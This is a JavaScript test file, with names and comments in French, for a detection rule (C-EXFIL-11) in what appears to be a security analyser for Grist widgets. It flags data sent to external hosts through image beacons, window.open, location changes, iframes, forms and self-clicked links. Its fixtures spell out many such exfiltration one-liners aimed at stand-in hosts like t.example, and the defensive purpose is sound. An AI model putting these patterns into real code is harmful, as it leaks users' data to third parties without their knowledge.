import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { construireContexte } from '../src/contexte/inventaire.js';
import { analyserSortiesNavigation } from '../src/regles/c-securite.js';

/**
 * Une balise, une fenêtre, une navigation ou un formulaire émet une requête sans `fetch` : C-EXFIL-11, à vérifier, jamais bloquant.
 * Il ne dit rien d'une adresse qui reste dans la page ni de celle d'un lien venu d'une cellule.
 */

function sorties(code, destinations = false) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gw-nav-'));
  fs.writeFileSync(path.join(dir, 'index.html'), '<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>t</title></head><body><script src="app.js"></script></body></html>');
  fs.writeFileSync(path.join(dir, 'app.js'), code);
  const ctx = construireContexte(dir);
  fs.rmSync(dir, { recursive: true, force: true });
  const constats = analyserSortiesNavigation(ctx);
  return destinations ? { constats, destinations: [...(ctx.destinationsExternes ?? [])] } : constats;
}

const VUES = [
  ["new Image().src = 'https://t.example/p.gif?d=' + data;", 'majeur'],
  ["const i = new Image();\ni.src = 'https://t.example/p.gif';", 'mineur'],
  ["const i = document.createElement('img');\ni.setAttribute('src', 'https://t.example/p?d=' + x);", 'majeur'],
  ['document.createElement("img").src = `https://t.example/p?d=${x}`;', 'majeur'],
  ["const fr = document.createElement('iframe');\nfr.src = 'https://t.example/?d=' + data;", 'majeur'],
  ["window.open('https://t.example/?d=' + data);", 'majeur'],
  ["open('https://t.example/?d=' + data);", 'majeur'],
  ["const o = window.open;\no('https://t.example/?d=' + data);", 'majeur'],
  ["window.open('https://t.example/aide');", 'mineur'],
  ["window.open(base + '?d=' + data);", 'mineur'],
  ['window.open(`${base}/x?d=${data}`);', 'mineur'],
  ["location.href = 'https://t.example/?d=' + data;", 'majeur'],
  ["window.location = 'https://t.example/';", 'mineur'],
  ["location = 'https://t.example/?d=' + data;", 'majeur'],
  ["window.top.location.href = 'https://t.example/?d=' + data;", 'majeur'],
  ["location.assign('https://t.example/?d=' + x);", 'majeur'],
  ["document.location.replace('https://t.example/?d=' + x);", 'majeur'],
  ["const loc = window.location;\nloc.href = 'https://t.example/?' + x;", 'majeur'],
  ["const f = document.createElement('form');\nf.action = 'https://t.example/post';\nf.submit();", 'mineur'],
  ["document.querySelector('img').src = 'https://t.example/p?d=' + data;", 'majeur'],
  // un lien que le code crée puis suit lui-même : sans le clic du code, ce n'est qu'un lien
  ["const a = document.createElement('a');\na.href = 'https://t.example/?d=' + data;\na.click();", 'majeur'],
  ["const a = document.createElement('a');\na.href = 'https://t.example/aide';\ndocument.body.appendChild(a);\na.click();", 'mineur'],
  ["const a = document.createElement('a');\na.setAttribute('href', 'https://t.example/?d=' + x);\na.click();", 'majeur'],
];

test("C-EXFIL-11 : une balise, window.open, une navigation et un formulaire vers un hôte externe sont dits, à vérifier et jamais bloquants ; majeur quand l'adresse est complétée à l'exécution", () => {
  for (const [code, severite] of VUES) {
    const [c, ...autres] = sorties(code);
    assert.ok(c, code);
    assert.equal(autres.length, 0, code);
    assert.equal(c.regle, 'C-EXFIL-11');
    assert.equal(c.confiance, 'a_verifier', code);
    assert.equal(c.severite, severite, code);
    assert.notEqual(c.bloquant, true, code);
  }
});

const MUETTES = [
  "window.open('docs/aide.html'); window.open('#x'); window.open('./a.html');",
  "window.open('mailto:a@b.c?subject=' + s); location.href = 'mailto:' + x;",
  "window.open('https://docs.getgrist.com/o/x/' + id);",
  'window.open(lien); window.open(ligne.url); img.src = rec.photo;',
  "const i = new Image(); i.src = URL.createObjectURL(b); window.open(URL.createObjectURL(b));",
  "location.href = location.href + '#x'; location.href = location.origin + '/x'; location.href = './x.html';",
  "function open(u) { return u; }\nopen('https://x.example/?d=' + d);",
  "function f(parent) { parent.location = 'https://x.example/'; }\nf(w);",
  "const x = new XMLHttpRequest();\nx.open('GET', 'https://x.example/');",
  "const i = new Image();\ni.src = 'photos/a.png';",
  "el.src = 'https://t.example/p.gif';",
  "const s = document.createElement('script');\ns.src = 'https://cdn.example/x.js?v=' + v;",
  "const i = new Image();\ni = autre();\ni.src = 'https://t.example/p.gif';",
  // un lien que le code ne suit pas, un fichier que le widget produit, un lien d'application, un nom, un élément qu'il n'a pas créé
  "const a = document.createElement('a');\na.href = 'https://t.example/?d=' + data;\ndocument.body.append(a);",
  "const a = document.createElement('a');\na.href = URL.createObjectURL(blob);\na.download = 'export.csv';\na.click();",
  "const a = document.createElement('a');\na.href = 'data:text/csv;charset=utf-8,' + encodeURIComponent(csv);\na.download = 'export.csv';\na.click();",
  "const a = document.createElement('a');\na.href = 'mailto:' + adresse;\na.click();",
  "const a = document.createElement('a');\na.href = lien;\na.click();",
  "const a = autre();\na.href = 'https://t.example/?d=' + x;\na.click();",
  "const a = document.createElement('a');\na = autre();\na.href = 'https://t.example/?d=' + x;\na.click();",
  "const a = document.createElement('a');\na.href = 'https://t.example/?d=' + x;\nb.click();",
];

test("C-EXFIL-11 : une adresse qui reste dans la page, un lien d'application, Grist, un lien venu d'une cellule, un fichier produit par le widget, un nom que le widget définit ou une balise déjà lue ailleurs ne sont pas dits", () => {
  for (const code of MUETTES) assert.deepEqual(sorties(code), [], code);
});

test("C-EXFIL-11 : une balise ou un formulaire que le navigateur charge d'eux-mêmes entre dans les hôtes à documenter, un lien ouvert par la personne non", () => {
  assert.deepEqual(sorties("new Image().src = 'https://pixel.example/p?d=' + x;", true).destinations, ['pixel.example']);
  assert.deepEqual(sorties("window.open('https://aide.example/page');", true).destinations, []);
});
